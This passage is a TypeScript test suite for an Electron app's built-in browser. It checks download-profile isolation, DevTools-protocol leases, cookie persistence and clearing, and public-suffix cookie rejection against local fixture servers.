import assert from 'node:assert/strict'
import { execFile } from 'node:child_process'
import { createHmac } from 'node:crypto'
import { once } from 'node:events'
import { existsSync } from 'node:fs'
import { createServer } from 'node:http'
import { connect } from 'node:net'
import { copyFile, mkdtemp, readFile, realpath, rm } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { fileURLToPath } from 'node:url'
import { promisify } from 'node:util'
import test from 'node:test'
import { build } from 'esbuild'
import { WebSocket } from 'ws'
import { _electron } from '@playwright/test'
import type { BrowserWindow, WebContents, WebContentsView, WebPreferences } from 'electron'
import type { BrowserRegistry } from './browser.ts'
import { BROWSER_ERROR } from '../browser.ts'
import { createBrowserHistory } from './history.ts'
import type { createBrowserReadGrants } from './grant.ts'
import { nativeFixture } from '../test-helpers/native.ts'
import type { createDownloadBrowserTransport, DownloadBrowserTransport } from './paperdownload.ts'

const DESKTOP_ROOT = fileURLToPath(new URL('../../', import.meta.url))

function scopeForDownload(key: string): string {
  const payload = Buffer.from(
    JSON.stringify({
      sessionId: 'fixture',
      runId: 'run',
      workspace: 'runs/run',
      expires: Math.floor(Date.now() / 1000) + 120,
    })
  ).toString('base64url')
  return payload + '.' + createHmac('sha256', Buffer.from(key, 'hex')).update(payload).digest('hex')
}

test(
  'Chromium rejects publisher domain cookies at public and private suffixes',
  { timeout: 30000 },
  async (context) => {
    const temporary = await realpath(await mkdtemp(join(tmpdir(), 'browser-cookie-boundary-')))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const app = await fixture.launch(() =>
      launchRegistryProbe('', temporary, false, join(temporary, 'home'), false, false, true)
    )
    const config = await app.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      await state.registry.dispatch({ kind: 'open' })
      state.downloadTransport = await state.createDownloadTransport({
        registry: () => state.registry,
        reveal() {},
        log() {},
      })
      return {
        environment: state.downloadTransport.environment,
        scopeKey: state.downloadTransport.scopeKey,
        ordinary: state.registry.snapshot().activeTabId,
      }
    })
    let socket: WebSocket | undefined
    try {
      const connection = JSON.parse(config.environment)
      const response = await fetch(`http://127.0.0.1:${connection.port}/download-browser`, {
        method: 'POST',
        headers: { 'x-scholarseed-download-key': connection.key },
        body: JSON.stringify({
          action: 'acquire',
          slot: 1,
          id: 'a'.repeat(32),
          scope: scopeForDownload(config.scopeKey),
        }),
      })
      const lease = (await response.json()) as { ok: boolean; endpoint: string }
      assert.equal(lease.ok, true)
      socket = new WebSocket(lease.endpoint)
      await once(socket, 'open')
      const command = async (method: string, params: object) => {
        const reply = once(socket!, 'message')
        socket!.send(JSON.stringify({ id: 1, method, params }))
        return JSON.parse((await reply)[0].toString())
      }
      const setCookie = (domain: string) =>
        command('Storage.setCookies', {
          cookies: [{ name: 'login', value: 'private-test-value', domain, secure: true }],
        })
      for (const domain of ['.com', '.co.uk', '.github.io']) {
        const refused = await setCookie(domain)
        assert.equal(refused.error.message, 'invalid_cookie')
        assert.doesNotMatch(JSON.stringify(refused), /private-test-value/)
      }
      assert.deepEqual((await setCookie('.publisher.co.uk')).result, {})
      assert.deepEqual((await setCookie('host.publisher.co.uk')).result, {})
      const { cookies } = (await command('Storage.getCookies', {})).result
      assert.deepEqual(
        cookies
          .map((cookie: { domain: string; hostOnly: boolean }) => [cookie.domain, cookie.hostOnly])
          .sort(),
        [
          ['.publisher.co.uk', false],
          ['host.publisher.co.uk', true],
        ]
      )
      const created = await command('Target.createTarget', {
        url: 'about:blank',
        background: false,
      })
      assert.ok(created.result?.targetId)
      assert.ok(config.ordinary)
      assert.equal(
        await app.evaluate(
          () => (globalThis as unknown as BrowserFixture).registry.snapshot().activeTabId
        ),
        config.ordinary
      )
    } finally {
      socket?.terminate()
      await app.evaluate(async () => {
        const state = globalThis as unknown as BrowserFixture
        await state.downloadTransport?.close()
        await state.registry.dispose()
      })
    }
  }
)

test(
  'background download targets preserve the selected browser page identity',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-download-background-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const application = await fixture.launch(() => launchRegistryProbe('', temporary))
    const result = await application.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const { registry } = state
      const { openedTabId: ordinary } = await registry.dispatch({ kind: 'open' })
      if (!ordinary) throw new Error('missing foreground browser target')
      const before = registry.menuTarget(ordinary)
      const profile = await registry.createDownloadContext(1)
      try {
        const background = await profile.createTarget('about:blank', true)
        const after = registry.menuTarget(ordinary)
        const active = registry.snapshot().activeTabId
        await registry.dispatch({ kind: 'select', tabId: background })
        return {
          before,
          after,
          active,
          ordinary,
          selected: registry.snapshot().activeTabId,
          background,
        }
      } finally {
        await profile.dispose()
      }
    })
    assert.deepEqual(result.after, result.before)
    assert.equal(result.active, result.ordinary)
    assert.equal(result.selected, result.background)
  }
)

test(
  'download target capacity is reclaimed only after a tab closes',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-download-capacity-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const application = await fixture.launch(() => launchRegistryProbe('', temporary))
    const result = await application.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const profile = await state.registry.createDownloadContext(1)
      try {
        const tabs = await Promise.all(
          Array.from({ length: 8 }, () => profile.createTarget('about:blank', true))
        )
        const overflow = await profile.createTarget('about:blank', true).then(
          () => null,
          (error: Error) => error.message
        )
        await profile.closeTarget(tabs[0])
        const replacement = await profile.createTarget('about:blank', true)
        return { overflow, count: profile.tabIds().length, replaced: !tabs.includes(replacement) }
      } finally {
        await profile.dispose()
      }
    })
    assert.deepEqual(result, { overflow: BROWSER_ERROR.cdpBusy, count: 8, replaced: true })
  }
)

test(
  'a rejected managed download reports the handoff failure to its navigation',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-download-handoff-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const application = await fixture.launch(() => launchRegistryProbe('', temporary))
    const result = await application.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const profile = await state.registry.createDownloadContext(1, () => {
        throw new Error('download unavailable')
      })
      try {
        const tabId = await profile.createTarget('about:blank', true)
        const contents = profile.target(tabId)
        contents.getURL = () => 'https://example.org/'
        contents.loadURL = async (url) => {
          profile.session.emit(
            'will-download',
            { preventDefault() {} },
            state.downloadItem(url, () => {}),
            contents
          )
          throw Object.assign(new Error('download handoff'), { code: 'ERR_FAILED' })
        }
        return await profile.navigate(tabId, 'https://example.org/paper.pdf').then(
          () => null,
          (error: Error) => error.message
        )
      } finally {
        await profile.dispose()
      }
    })
    assert.equal(result, BROWSER_ERROR.automaticDownloadUnavailable)
  }
)

test(
  'download profiles persist independently and never enter public or Agent targets',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-download-profile-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const application = await fixture.launch(() => launchRegistryProbe('', temporary))
    await application.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const { registry } = state
      await registry.dispatch({ kind: 'open' })
      const ordinary = registry.snapshot().activeTabId!
      const first = await registry.createDownloadContext(1)
      const second = await registry.createDownloadContext(2)
      const tabId = await first.createTarget('about:blank', true)
      if (!registry.isDownloadTarget(tabId) || registry.isDownloadTarget(ordinary))
        throw new Error('Download target classification is incorrect')
      if (registry.snapshot().activeTabId !== ordinary)
        throw new Error('Background download stole the active page')
      const identity = await registry.page({ kind: 'target', tabId })
      if (!identity.ok || identity.target.tabId !== tabId)
        throw new Error('Background download cannot be identified for reveal')
      if (registry.snapshot().activeTabId !== ordinary)
        throw new Error('Identity lookup changed the active page')
      let inactiveActionDenied = false
      try {
        await registry.page({ kind: 'zoom', target: identity.target, factor: 1.25 })
      } catch {
        inactiveActionDenied = true
      }
      if (!inactiveActionDenied) throw new Error('Inactive page action was permitted')
      if (!first.session.isPersistent()) throw new Error('Download profile is not persistent')
      await first.session.cookies.set({ url: 'https://example.org', name: 'login', value: 'first' })
      if ((await registry.target(ordinary).session.cookies.get({ name: 'login' })).length)
        throw new Error('Download login reached the ordinary browser')
      if ((await second.session.cookies.get({ name: 'login' })).length)
        throw new Error('Profiles share cookies')
      if (registry.externalTabIds().includes(tabId))
        throw new Error('Download page exposed to public CDP')
      for (const access of [
        () => registry.externalTarget(tabId),
        () => registry.agentTarget(tabId),
        () => registry.agentNavigationTarget(tabId),
        () => second.target(tabId),
      ]) {
        let denied = false
        try {
          access()
        } catch {
          denied = true
        }
        if (!denied) throw new Error('Foreign access was permitted')
      }
      let busy = false
      try {
        await registry.createDownloadContext(1)
      } catch {
        busy = true
      }
      if (!busy) throw new Error('Profile allowed concurrent owners')
      await first.dispose()
      if (registry.snapshot().tabs.some((tab) => tab.tabId === tabId))
        throw new Error('Lease left its page open')
      let releasedTargetDenied = false
      try {
        await registry.page({ kind: 'target', tabId })
      } catch {
        releasedTargetDenied = true
      }
      if (!releasedTargetDenied) throw new Error('Released target identity remained accessible')
      const reused = await registry.createDownloadContext(1)
      if ((await reused.session.cookies.get({ name: 'login' }))[0]?.value !== 'first')
        throw new Error('Login did not survive lease release')
      await reused.dispose()
      await second.dispose()
      await registry.dispose()
    })
  }
)

interface BrowserFixture {
  ready: Promise<void>
  logs: string[]
  nativeChildTargets: { type: string; nested: boolean }[]
  throwSearchLogs: boolean
  publishedSnapshots: number
  visibilityChanges: number
  registry: BrowserRegistry
  browserWindow: BrowserWindow
  downloadItem(url: string, onSave: () => void): Electron.DownloadItem
  createSearchGrants: typeof createBrowserReadGrants
  createDownloadTransport(
    options: Omit<Parameters<typeof createDownloadBrowserTransport>[0], 'handoff' | 'claimPool'>
  ): Promise<DownloadBrowserTransport>
  downloadTransport?: DownloadBrowserTransport
  finishDownload(popup?: boolean): Promise<void>
}

for (const backend of ['playwright', 'patchright'])
  test(
    `paper-dl ${backend} connection survives workers, owns dedicated pages and preserves login on release`,
    {
      timeout: 30_000,
      skip:
        backend === 'patchright' && !process.env.SCHOLARSEED_PYTHON
          ? 'Set SCHOLARSEED_PYTHON to the provisioned paper-dl interpreter'
          : false,
    },
    async (context) => {
      const temporary = await realpath(await mkdtemp(join(tmpdir(), 'browser-paper-dl-')))
      const publisher = createServer((request, response) => {
        const pathname = new URL(request.url!, 'http://example.org').pathname
        if (pathname === '/worker.js') {
          response.writeHead(200, { 'content-type': 'application/javascript' })
          response.end('postMessage("ready")')
          return
        }
        response.writeHead(200, { 'content-type': 'text/html' })
        if (pathname === '/frame') {
          response.end(
            '<html><body>Frame fixture<script>window.worker = new Worker("/worker.js"); worker.onmessage = () => parent.postMessage("frame-ready", "*")</script></body></html>'
          )
          return
        }
        response.end(
          '<html><head><title>Fetch roundtrip</title></head><body>Publisher fixture<script>window.worker = new Worker("/worker.js"); worker.onmessage = () => { window.workerReady = true }; window.onmessage = event => { if (event.data === "frame-ready") window.frameReady = true }</script><iframe src="http://example.net/frame"></iframe></body></html>'
        )
      })
      publisher.listen(0, '127.0.0.1')
      await once(publisher, 'listening')
      context.after(async () => {
        publisher.closeAllConnections()
        await new Promise<void>((resolve) => publisher.close(() => resolve()))
      })
      const proxy = `http://127.0.0.1:${(publisher.address() as { port: number }).port}`
      const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
      const application = await fixture.launch(() =>
        launchRegistryProbe('', temporary, false, join(temporary, 'home'), false, false, true)
      )
      const config = await application.evaluate(async (_electron, proxy) => {
        const state = globalThis as unknown as BrowserFixture
        await state.ready
        state.nativeChildTargets = []
        await state.registry.dispatch({ kind: 'open' })
        const createContext = state.registry.createDownloadContext.bind(state.registry)
        state.registry.createDownloadContext = async (...parameters) => {
          const context = await createContext(...parameters)
          await context.session.setProxy({ mode: 'fixed_servers', proxyRules: proxy })
          const createTarget = context.createTarget.bind(context)
          context.createTarget = async (...parameters) => {
            const tabId = await createTarget(...parameters)
            context.target(tabId).debugger.on('message', (_event, method, params, sessionId) => {
              if (method === 'Target.attachedToTarget')
                state.nativeChildTargets.push({
                  type: params.targetInfo.type,
                  nested: Boolean(sessionId),
                })
            })
            return tabId
          }
          return context
        }
        state.downloadTransport = await state.createDownloadTransport({
          registry: () => state.registry,
          reveal() {},
          log: (message) => state.logs.push(message),
        })
        return {
          environment: state.downloadTransport.environment,
          scopeKey: state.downloadTransport.scopeKey,
        }
      }, proxy)
      const configuration = JSON.parse(config.environment)
      const scope = scopeForDownload(config.scopeKey)
      const request = async (action: string) => {
        const response = await fetch(`http://127.0.0.1:${configuration.port}/download-browser`, {
          method: 'POST',
          headers: { 'x-scholarseed-download-key': configuration.key },
          body: JSON.stringify({ action, id: 'a'.repeat(32), slot: 1, scope }),
        })
        const result = (await response.json()) as {
          ok: boolean
          endpoint: string
          scratch: string
          error?: string
        }
        assert.equal(
          result.ok,
          true,
          result.error ??
            JSON.stringify(
              await application.evaluate(() => (globalThis as unknown as BrowserFixture).logs)
            )
        )
        return result
      }
      try {
        for (const restore of [false, true]) {
          const lease = await request('acquire')
          const readyFile = join(lease.scratch, 'client-ready')
          const savedFile = join(temporary, 'download.pdf')
          const downloading = promisify(execFile)(
            backend === 'patchright' ? process.env.SCHOLARSEED_PYTHON! : process.execPath,
            backend === 'patchright'
              ? [
                  '-c',
                  `
import os
from pathlib import Path
from patchright.sync_api import sync_playwright
with sync_playwright() as driver:
    browser = driver.chromium.connect_over_cdp(os.environ['TEST_ENDPOINT'])
    context = browser.contexts[0]
    if ${restore ? 'True' : 'False'}:
        assert context.cookies('https://example.org')[0]['value'] == 'retained'
    else:
        context.add_cookies([{'url': 'https://example.org', 'name': 'login', 'value': 'retained'}])
    page = context.new_page()
    assert page.url == 'about:blank'
    context.add_init_script('document.addEventListener("DOMContentLoaded", () => document.documentElement.setAttribute("data-probe", "injected"))')
    page.goto('http://example.org/protocol-probe')
    page.wait_for_function('window.workerReady === true && window.frameReady === true')
    assert page.title() == 'Fetch roundtrip'
    assert page.locator('html').get_attribute('data-probe') == 'injected'
    page.route('**/fulfilled', lambda route: route.fulfill(status=200, content_type='text/html', body='<title>Fulfilled</title>'))
    page.goto('http://example.org/fulfilled')
    assert page.title() == 'Fulfilled'
    with page.expect_download() as pending:
        Path(os.environ['READY_FILE']).write_text('ready')
    pending.value.save_as(os.environ['SAVED_FILE'])
    assert Path(os.environ['SAVED_FILE']).read_text() == '%PDF-fixture'
    page.close()
    page = context.new_page()
    page.route('**/paused', lambda route: browser.close())
    try:
        page.goto('http://example.org/paused')
        raise AssertionError('Disconnected navigation unexpectedly completed')
    except Exception as error:
        assert 'closed' in str(error), str(error)
    browser.close()
`,
                ]
              : [
                  '--input-type=module',
                  '-e',
                  `
        import assert from 'node:assert/strict';
        import { writeFileSync, readFileSync } from 'node:fs';
        import { chromium } from '@playwright/test';
        const browser = await chromium.connectOverCDP(process.env.TEST_ENDPOINT);
        const context = browser.contexts()[0];
        if (${restore}) assert.equal((await context.cookies('https://example.org'))[0].value, 'retained');
        else await context.addCookies([{url:'https://example.org',name:'login',value:'retained'}]);
        const page = await context.newPage();
        assert.equal(page.url(), 'about:blank');
        await page.goto('http://example.org/protocol-probe');
        await page.waitForFunction(() => window.workerReady === true && window.frameReady === true);
        const pending = page.waitForEvent('download');
        writeFileSync(process.env.READY_FILE, 'ready');
        const download = await pending;
        await download.saveAs(process.env.SAVED_FILE);
        assert.equal(readFileSync(process.env.SAVED_FILE, 'utf8'), '%PDF-fixture');
        await page.close();
        await context.newPage();
        await browser.close();
      `,
                ],
            {
              cwd: DESKTOP_ROOT,
              env: {
                ...process.env,
                TMPDIR: lease.scratch,
                TMP: lease.scratch,
                TEMP: lease.scratch,
                TEST_ENDPOINT: lease.endpoint,
                READY_FILE: readyFile,
                SAVED_FILE: savedFile,
              },
              timeout: 10_000,
            }
          )
          void downloading.catch(() => {})
          const deadline = Date.now() + 5_000
          while (!existsSync(readyFile) && Date.now() < deadline)
            await new Promise((resolve) => setTimeout(resolve, 20))
          if (!existsSync(readyFile)) {
            context.diagnostic(
              JSON.stringify(
                await application.evaluate(() =>
                  (globalThis as unknown as BrowserFixture).logs.slice(-30)
                )
              )
            )
            await downloading
          }
          assert.ok(existsSync(readyFile), `${backend} download listener ready`)
          const childTargets = await application.evaluate(
            () => (globalThis as unknown as BrowserFixture).nativeChildTargets
          )
          assert.ok(childTargets.some((target) => target.type === 'iframe'))
          assert.ok(childTargets.some((target) => target.type === 'worker' && target.nested))
          assert.ok(childTargets.some((target) => target.type === 'worker' && !target.nested))
          assert.equal(
            await application.evaluate(() => {
              const { registry } = globalThis as unknown as BrowserFixture
              return registry.isDownloadTarget(registry.snapshot().activeTabId!)
            }),
            false,
            'Download page creation must not steal the ordinary page'
          )
          await application.evaluate(
            (_electron, popup) => (globalThis as unknown as BrowserFixture).finishDownload(popup),
            restore
          )
          await downloading
          await request('release')
          const tabs = await application.evaluate(
            () => (globalThis as unknown as BrowserFixture).registry.snapshot().tabs.length
          )
          assert.equal(tabs, 1)
        }
      } finally {
        await application.evaluate(async () => {
          const state = globalThis as unknown as BrowserFixture
          await state.downloadTransport?.close()
          await state.registry.dispose()
        })
      }
    }
  )

test(
  'download leases reject page creation during and after a full clear',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-download-clear-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const application = await fixture.launch(() => launchRegistryProbe('', temporary))
    await application.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const profile = await state.registry.createDownloadContext(1)
      let proceed!: () => void
      await profile.session.cookies.set({
        url: 'https://example.org',
        name: 'login',
        value: 'private',
      })
      let entered!: () => void
      const reached = new Promise<void>((resolve) => {
        entered = resolve
      })
      const paused = new Promise<void>((resolve) => {
        proceed = resolve
      })
      const clearing = state.registry.clearData({ kind: 'clear-all' }, async () => {
        entered()
        await paused
      })
      await reached
      let deniedDuring = false
      try {
        await profile.createTarget('about:blank', false)
      } catch {
        deniedDuring = true
      }
      proceed()
      await clearing
      if ((await profile.session.cookies.get({ name: 'login' })).length)
        throw new Error('Full clear retained the publisher login')
      let deniedAfter = false
      try {
        await profile.createTarget('about:blank', false)
      } catch {
        deniedAfter = true
      }
      const replacement = await state.registry.createDownloadContext(1)
      await profile.dispose()
      await replacement.createTarget('about:blank', true)
      await replacement.dispose()
      await state.registry.dispose()
      if (!deniedDuring || !deniedAfter) throw new Error('A cleared download lease created a page')
    })
  }
)

test(
  'a failed publisher clear quarantines only that slot until a confirmed clear',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-download-partial-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const app = await fixture.launch(() => launchRegistryProbe('', temporary))
    const result = await app.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const registry = state.registry
      const first = await registry.createDownloadContext(1)
      const second = await registry.createDownloadContext(2)
      const clear = first.session.clearData.bind(first.session)
      const marker = { url: 'https://example.org', name: 'marker', value: 'marker' }
      await second.session.cookies.set(marker)
      first.session.clearData = async () => {
        throw new Error('clear failed')
      }
      try {
        const failure = await registry
          .clearData({ kind: 'clear-all' })
          .catch((error: Error) => error.message)
        const remaining = (await second.session.cookies.get({ name: marker.name })).length
        await first.dispose()
        const blocked = await registry.createDownloadContext(1).then(
          () => false,
          () => true
        )
        first.session.clearData = clear
        await registry.clearData({ kind: 'clear-all' })
        await (await registry.createDownloadContext(1)).dispose()
        return { failure, remaining, blocked }
      } finally {
        first.session.clearData = clear
        await registry.dispose()
      }
    })
    assert.deepEqual(result, { failure: BROWSER_ERROR.partialClear, remaining: 0, blocked: true })
  }
)

test(
  'a failed publisher flush can be retried without reviving the original context',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-download-flush-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const app = await fixture.launch(() => launchRegistryProbe('', temporary))
    const result = await app.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const { registry } = state
      const profile = await registry.createDownloadContext(1)
      const cookies = profile.session.cookies
      const flush = cookies.flushStore.bind(cookies)
      try {
        cookies.flushStore = async () => {
          throw new Error('flush failed')
        }
        const failure = await profile.dispose().then(
          () => null,
          (error: Error) => error.message
        )
        const blocked = await registry.createDownloadContext(1).then(
          () => false,
          () => true
        )
        const retired = await profile.createTarget('about:blank', true).then(
          () => false,
          () => true
        )
        cookies.flushStore = flush
        await profile.dispose()
        const fresh = await registry.createDownloadContext(1)
        fresh.requireCurrent()
        await fresh.dispose()
        return { failure, blocked, retired }
      } finally {
        cookies.flushStore = flush
        await registry.dispose()
      }
    })
    assert.deepEqual(result, { failure: 'flush failed', blocked: true, retired: true })
  }
)

test(
  'download lease release cancels and joins its downloads before profile reuse',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-download-drain-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const application = await fixture.launch(() => launchRegistryProbe('', temporary))
    await application.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const profile = await state.registry.createDownloadContext(1)
      const tabId = await profile.createTarget('about:blank', false)
      const contents = profile.target(tabId)
      contents.getURL = () => 'https://example.org/'
      let saved = false
      let cancelled = false
      const item = state.downloadItem('https://example.org/paper.pdf', () => {
        saved = true
      })
      item.cancel = () => {
        cancelled = true
      }
      profile.session.emit(
        'will-download',
        {
          preventDefault() {
            throw new Error('Download was rejected')
          },
        },
        item,
        contents
      )
      if (!saved) throw new Error('Download did not enter the registry')
      let released = false
      const releasing = profile.dispose().then(() => {
        released = true
      })
      await new Promise((resolve) => setTimeout(resolve, 100))
      const releasedBeforeDone = released
      let busy = false
      try {
        await state.registry.createDownloadContext(1)
      } catch {
        busy = true
      }
      item.emit('done', {}, 'cancelled')
      await releasing
      const reused = await state.registry.createDownloadContext(1)
      await reused.dispose()
      await state.registry.dispose()
      if (!cancelled || releasedBeforeDone || !busy)
        throw new Error('Profile was released before its download finished')
    })
  }
)

test(
  'download profile cookies survive an Electron process restart',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-download-restart-'))
    const before = nativeFixture(context, () => {})
    const after = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const original = await before.launch(() => launchRegistryProbe('', temporary))
    await original.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const profile = await state.registry.createDownloadContext(1)
      await profile.session.cookies.set({
        url: 'https://example.org',
        name: 'persistent-login',
        value: 'retained',
        expirationDate: Date.now() / 1000 + 3600,
      })
      await profile.dispose()
      await state.registry.dispose()
    })
    await before.close()
    const restarted = await after.launch(() => launchRegistryProbe('', temporary))
    const retained = await restarted.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const profile = await state.registry.createDownloadContext(1)
      const cookies = await profile.session.cookies.get({ name: 'persistent-login' })
      await profile.dispose()
      await state.registry.dispose()
      return cookies.map((cookie) => cookie.value)
    })
    assert.deepEqual(retained, ['retained'])
  }
)

test(
  'failed download cancellation retains the slot until the download finishes',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-download-failure-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const application = await fixture.launch(() => launchRegistryProbe('', temporary))
    await application.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const profile = await state.registry.createDownloadContext(1)
      const tabId = await profile.createTarget('about:blank', false)
      const contents = profile.target(tabId)
      contents.getURL = () => 'https://example.org/'
      const item = state.downloadItem('https://example.org/paper.pdf', () => {})
      item.cancel = () => {
        throw new Error('cancel-failure')
      }
      profile.session.emit(
        'will-download',
        {
          preventDefault() {
            throw new Error('Download was rejected')
          },
        },
        item,
        contents
      )
      let releaseFailed = false
      try {
        await profile.dispose()
      } catch {
        releaseFailed = true
      }
      let busy = false
      try {
        await state.registry.createDownloadContext(1)
      } catch {
        busy = true
      }
      if (!releaseFailed || !busy) throw new Error('Download cleanup failure was lost')
      item.emit('done', {}, 'cancelled')
      await Promise.all([profile.dispose(), profile.dispose()])
      const replacement = await state.registry.createDownloadContext(1)
      await replacement.dispose()
      await state.registry.dispose()
    })
  }
)

test(
  'clear-all retries an interrupted download session drain before clearing publisher data',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-download-clear-retry-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const application = await fixture.launch(() => launchRegistryProbe('', temporary))
    await application.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const profile = await state.registry.createDownloadContext(1)
      const publisherSession = profile.session
      const closeConnections = publisherSession.closeAllConnections.bind(publisherSession)
      const url = 'https://example.org'
      await publisherSession.cookies.set({
        url,
        name: 'publisher-session',
        value: 'fixture',
      })
      publisherSession.closeAllConnections = async () => {
        throw new Error('connection drain interrupted')
      }
      const clear = () => state.registry.clearData({ kind: 'clear-all' }, () => profile.dispose())
      let failed = false
      try {
        await clear()
      } catch {
        failed = true
      } finally {
        publisherSession.closeAllConnections = closeConnections
      }
      if (!failed || !(await publisherSession.cookies.get({ url })).length)
        throw new Error('Data was cleared before the previous browser context drained')
      await clear()
      if ((await publisherSession.cookies.get({ url })).length)
        throw new Error('Publisher data survived a confirmed clear')
      const replacement = await state.registry.createDownloadContext(1)
      await replacement.dispose()
      await state.registry.dispose()
    })
  }
)

test(
  'closing the native window disposes its browser registry',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-close-disposal-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const application = await fixture.launch(() => launchRegistryProbe('', temporary))
    await application.evaluate(async ({ app }) => {
      await app.whenReady()
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const { browserWindow, registry } = state
      await registry.dispatch({ kind: 'open' })
      const tab = registry.target(registry.snapshot().activeTabId!)
      const keepRunning = () => {}
      app.on('window-all-closed', keepRunning)
      try {
        browserWindow.destroy()
        await registry.dispose()
      } finally {
        app.removeListener('window-all-closed', keepRunning)
      }
      if (!tab.isDestroyed()) throw new Error('Browser tab survived native window closure')
    })
  }
)

test(
  'an aborted Electron fixture exits even when the application refuses to quit',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-aborted-fixture-'))
    const controller = new AbortController()
    const fixture = nativeFixture(
      { signal: controller.signal, after: context.after.bind(context) },
      () => rm(temporary, { recursive: true, force: true })
    )
    const application = await fixture.launch(() => launchRegistryProbe('', temporary))
    await application.evaluate(async ({ app }) => {
      await app.whenReady()
      await (globalThis as unknown as BrowserFixture).ready
      app.on('before-quit', (event) => event.preventDefault())
    })
    const child = application.process()
    controller.abort(new Error('fixture deadline expired'))
    await fixture.close()
    assert.ok(child.exitCode !== null || child.signalCode !== null)
    assert.equal(existsSync(temporary), false)
  }
)

test(
  'continuous native bounds update geometry without broadcasting business snapshots or repeatedly raising layers',
  { timeout: 30000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-layout-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        const state = globalThis as unknown as BrowserFixture
        await state.ready
        state.browserWindow.show()
        await state.registry.dispatch({ kind: 'open' })
        const tabId = state.registry.snapshot().activeTabId!
        const initialPublished = state.publishedSnapshots
        const initialVisibility = state.visibilityChanges
        for (let index = 0; index < 20; index++)
          await state.registry.dispatch({
            kind: 'bounds',
            tabId,
            x: index,
            y: 80,
            width: 500 - index,
            height: 500,
            visible: true,
          })
        return {
          published: state.publishedSnapshots - initialPublished,
          visibility: state.visibilityChanges - initialVisibility,
        }
      })
      assert.deepEqual(result, { published: 0, visibility: 1 })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'browser publishes the pending address and ends initial loading before subresources finish',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-readiness-'))
    let respond: (() => void) | undefined
    let finishImage: (() => void) | undefined
    let requestStarted: (() => void) | undefined
    let imageRequested: (() => void) | undefined
    const started = new Promise<void>((resolve) => {
      requestStarted = resolve
    })
    const image = new Promise<void>((resolve) => {
      imageRequested = resolve
    })
    const server = createServer((request, response) => {
      if (request.url === '/image') {
        finishImage = () => {
          finishImage = undefined
          response.end('image')
        }
        imageRequested!()
      } else {
        respond = () => {
          respond = undefined
          response.setHeader('content-type', 'text/html')
          response.end('<main>Visible content</main><img src="/image">')
        }
        requestStarted!()
      }
    })
    server.listen(0, '127.0.0.1')
    await once(server, 'listening')
    const address = server.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const application = await launchRegistryProbe(origin, temporary, false, join(temporary, 'home'))
    try {
      const navigation = application.evaluate(async (_electron, origin) => {
        const state = globalThis as unknown as BrowserFixture
        await state.ready
        await state.registry.dispatch({ kind: 'open', input: `${origin}/page` })
      }, origin)
      await started
      const pending = await application.evaluate(
        () => (globalThis as unknown as BrowserFixture).registry.snapshot().tabs[0]
      )
      const ready = application.evaluate(async () => {
        const { registry } = globalThis as unknown as BrowserFixture
        const contents = registry.target(registry.snapshot().tabs[0].tabId)
